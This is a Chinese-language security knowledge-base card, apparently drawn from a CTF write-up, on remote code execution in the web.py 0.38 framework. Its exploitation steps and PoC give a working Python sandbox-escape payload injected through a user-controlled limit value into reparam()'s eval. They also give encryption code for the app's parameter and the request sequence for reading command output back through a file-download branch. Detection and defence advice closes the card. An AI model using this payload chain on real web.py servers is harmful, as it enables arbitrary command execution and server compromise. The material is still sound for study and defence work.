---
id: web-python-framework-webpy-reparam-eval-expression-injection-rce
title: web.py 0.38 查询参数 reparam() eval 注入：可控 limit 拼入 SQL 后 ${Python 表达式} 被 $ 插值求值，经 catch_warnings._module.__builtins__ 调 os.system 实现 RCE
type: scenario
domain: web
path: web/python/framework
technique: webpy-reparam-eval-expression-injection-rce
tags:
- web
- python
- webpy
- framework
- eval-injection
- expression-injection
- sql-query-interpolation
- rce
- sandbox-escape
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1411
  verified_at: '2026-12-20T07:27:59+08:00'
  notes: 已对照原文及9张截图核对：app.py 的 db.select('posts', limit=limit, order='ups desc')、method=='p'→limit=s.get('l')→get_posts(limit)（图05/07）、web.py db.py reparam eval(chunk, dictionary) 源码及入口说明（图08/正文）、payload 用 catch_warnings._module.__builtins__ 调 os.system 写 /tmp 再走 m=d 下载读回与原文一致；web.py 0.38 为示例 requirements.txt 锁定版本，原文未给受影响区间故不设 affected_versions；未实际复现
url: /docs/web/python/framework/web-python-framework-webpy-reparam-eval-expression-injection-rce/
draft: false
kb_aliases:
- web.py reparam eval
- web.py 0.38 RCE
- web.py db.select limit 注入
- web.py 表达式注入
- web.py $ 插值 eval
- web.py SQL 参数代码执行
---

## 一句话结论

web.py 的 `db.select(...)` 把调用方传入的 `limit`/`where` 等查询子句字符串拼进 SQL 后交给 `reparam()` 做 `$` 插值，而 `reparam()` 对 `${...}` 片段直接 `eval(chunk, dictionary)`；当应用把用户可控字符串当作 `limit` 传给 `db.select('posts', limit=limit, ...)` 时，在值里放 `${(lambda ...: ... )()}` 就会在 eval 中执行任意 Python——用 `().__class__.__base__.__subclasses__()` 找到 `catch_warnings` 取 `_module.__builtins__['__import__']('os').system(...)` 执行命令，再把输出写 `/tmp` 用应用自带文件下载读回，即得 RCE。

## 原理

- **web.py 的 $ 插值**：`web/db.py` 的 `reparam(string_, dictionary)` 遍历 `_interpolate(string_)` 找到的片段，对 live 片段执行 `v = eval(chunk, dictionary)` 再 `sqlquote(v)`；扫描原文注释列出 `reparam()` 的入口是 `_where()`、`query()` 和 `gen_clause()`。
- **用户输入如何到 eval**：示例应用 `if method == 'p': limit = s.get('l'); ... get_posts(limit)`，而 `get_posts` 里 `db.select('posts', limit=limit, order='ups desc')`。`select` 用 `gen_clause` 把 `limit` 原样拼进 SQL 的 `LIMIT <limit>`，随后整条 SQL 经 `reparam()` 解析 `$` 插值——`limit` 字符串里的 `${...}` 就被当作表达式 `eval`。只要应用把请求可控的字符串当 limit（或拼进 where 等子句），即命中。
- **沙箱/内置可达**：payload 用 Python 对象模型 `().__class__.__base__.__subclasses__()` 遍历 `object` 的所有子类，挑出 `warnings.catch_warnings`，实例化后 `. _module.__builtins__` 就是 builtins 字典，取 `'__import__'('os').system(cmd)`。这是 Python 2.7 环境常用的 builtins 可达技巧（示例应用为 py2 语法）。
- **应用层约束（同一案例）**：参数 `?s=` 是应用用 DES-ECB `encrypt()` 过的 `urlencode` 串（`ENCRPYTION_KEY` 即另一问的密钥，可用分组密码分析恢复）；构造 payload 时要在本地同样 `urlencode({'m':'p','l':payload})` 再做 `encrypt()` 得到 `?s=` hex。若应用直接暴露明文参数，则无此步骤。
- **无回显 → 写文件 + 下载读回**：`os.system` 的输出不回到页面，文章把结果重定向到 `/tmp/gml.txt`（`ls / > /tmp/gml.txt`），再用应用的 `m=d&f=/tmp/gml.txt` 分支（`os.path.exists` → `basename` → `open(f,'rb').read()` 直接返回文件）下载读回；看到 `/read_flag` 后可执行程序后再改成 `/read_flag > /tmp/gml.txt` 拿 flag。
- **成立条件**：web.py 0.38（示例 `requirements.txt` 锁定版本）`reparam` 仍用 eval；方法 `m` 校验为 `list('rdp')` 中的 'p' 放行；limit 未做 int() 收敛。

## 触发条件

- 应用使用 web.py（文章示例 0.38）且把用户可控字符串作为 `limit` 等查询子句参数传入 `db.select(...)`，或进入 `_where()/query()/gen_clause()` 的 `$` 插值路径。
- 该参数可从请求侧控制（可能需先通过应用的加密/编码层，如本例 DES-ECB）。
- 运行环境为 Python 2（`catch_warnings._module.__builtins__` gadget 适用）；Python 3 需另找 builtins/函数可达链。
- 有回显或可写文件再读回的通道（应用的文件下载、静态目录、可访问的 /tmp 等）。

## 利用步骤

1. 读源码：页面/应用的文件下载可拿到 `app.py`（`m=d&f=app.py`），看到 `db.select('posts', limit=limit, order='ups desc')` 与 `limit = s.get('l')`；`requirements.txt` 显示 web.py 0.38。
2. 追 web.py `db.py`：`reparam()` 里 `eval(chunk, dictionary)`，入口 `_where()/query()/gen_clause()`；确认 `limit` 被拼进 SQL 并经受 `$` 插值。
3. 构造 `l` 为表达式字符串：`${(lambda getthem=([x for x in ().__class__.__base__.__subclasses__() if x.__name__=='catch_warnings'][0]()._module.__builtins__):getthem['__import__']('os').system('ls / > /tmp/gml.txt'))()}`。
4. 打包请求：`urllib.urlencode({'m':'p','l':payload})` → 应用 `encrypt()` → `GET /?s=<hex>`；`method=='p'` 通过校验后 `get_posts(limit)` 进入 `db.select` → `reparam` eval → 命令执行。
5. 下载回显：`GET /?s=<encrypt(urlencode({'m':'d','f':'/tmp/gml.txt'}))>` 读回 `ls /` 结果，发现 `/read_flag`。
6. 改 `os.system('/read_flag > /tmp/gml.txt')` 重复步骤 4-5，得到 flag。
7. （若参数加密且密钥未知）先做 DES-ECB 密钥恢复（见关联卡），再按上面加密 payload。

## PoC

```python
import urllib, urlparse
from Crypto.Cipher import DES

KEY = '<app ENCRPYTION_KEY，可从应用泄露/密码分析恢复>'

def encrypt(s):
    length = DES.block_size - (len(s) % DES.block_size)
    s = s + chr(length) * length
    return DES.new(KEY, DES.MODE_ECB).encrypt(s).encode('hex')

payload = "${(lambda getthem=([x for x in ().__class__.__base__.__subclasses__() if x.__name__=='catch_warnings'][0]()._module.__builtins__):getthem['__import__']('os').system('ls / > /tmp/gml.txt'))()}"

print encrypt(urllib.urlencode({'m': 'p', 'l': payload}))                # -> ?s=<hex> 触发 eval
print encrypt(urllib.urlencode({'m': 'd', 'f': '/tmp/gml.txt'}))         # -> ?s=<hex> 下载输出
```

```text
GET /?s=<encrypt(m=p&l=${...os.system('ls / > /tmp/gml.txt')...})>   → 触发 reparam eval，命令执行
GET /?s=<encrypt(m=d&f=/tmp/gml.txt)>                               → 读回 ls 输出，发现 /read_flag
GET /?s=<encrypt(m=p&l=${...os.system('/read_flag > /tmp/gml.txt')...})> + 同上 → 读回 flag
```

## 变体与关联

- **根因来源**：`reparam()` 的 eval 早在 2014 年就有公开的 web.py 框架 RCE 分析（“Remote code execution in web.py framework”）；文章示例的 `requirements.txt` 锁定 web.py 0.38 仍受影响（作者称“洞还没修彻底”）。
- **关联（同文的加密层）**：[[ctf-crypto-des-ecb-pkcs5-padding-known-plaintext-parity-key-bruteforce]] 恢复应用 DES-ECB 密钥；若目标不加密参数，则无需此步。
- **其他入口**：`_where()`（where= 用户可控字符串）、`query()`、`gen_clause()`（limit/order 等）——凡能把用户字符串带进被 `reparam` 处理的 SQL 文本即成立。
- **表达式变体**：Python 2 还可用 `[].__class__.__base__.__subclasses__()` 找 `file`/`subprocess` 等类；Python 3 需替换可达 builtins 的链；`${...}` 里可直接写简单表达式（如 `__import__` 若在 dictionary 可见范围内）。
- **边界**：limit 被强制 `int()`、web.py 已修复/未使用 eval 插值、请求参数无法到达 `gen_clause`、无回显且无法写文件时不成立。

## 检测与防御

- **检测**：请求中出现 `${`、`__subclasses__`、`__builtins__`、`os.system`、`catch_warnings` 等（若经应用加密则需结合源码/日志）；`reparam` 处于调用栈的异常日志（eval 报错会打印 `e.message`）；`/tmp` 下出现不明文本文件；页面提供任意文件下载配合的读取行为。
- **防御**：升级 web.py 到修复版本或打补丁（不要把用户值当 SQL 插值片段 eval）；`limit` 等一律 `int()` 强转/白名单数字；不要将请求参数直接传给 `db.select` 的 `limit/where/order`；对 `?s=` 这类应用层加密参数做完整性保护（签名）而非仅加密；最小化文件下载功能（限制目录、白名单文件）。
- **应急**：排查 web.py 日志与 /tmp，检查是否写入 web 目录/ cron；重置应用密钥与凭据；访问控制上限制 `/tmp` 文件被 Web 服务读取的路径。
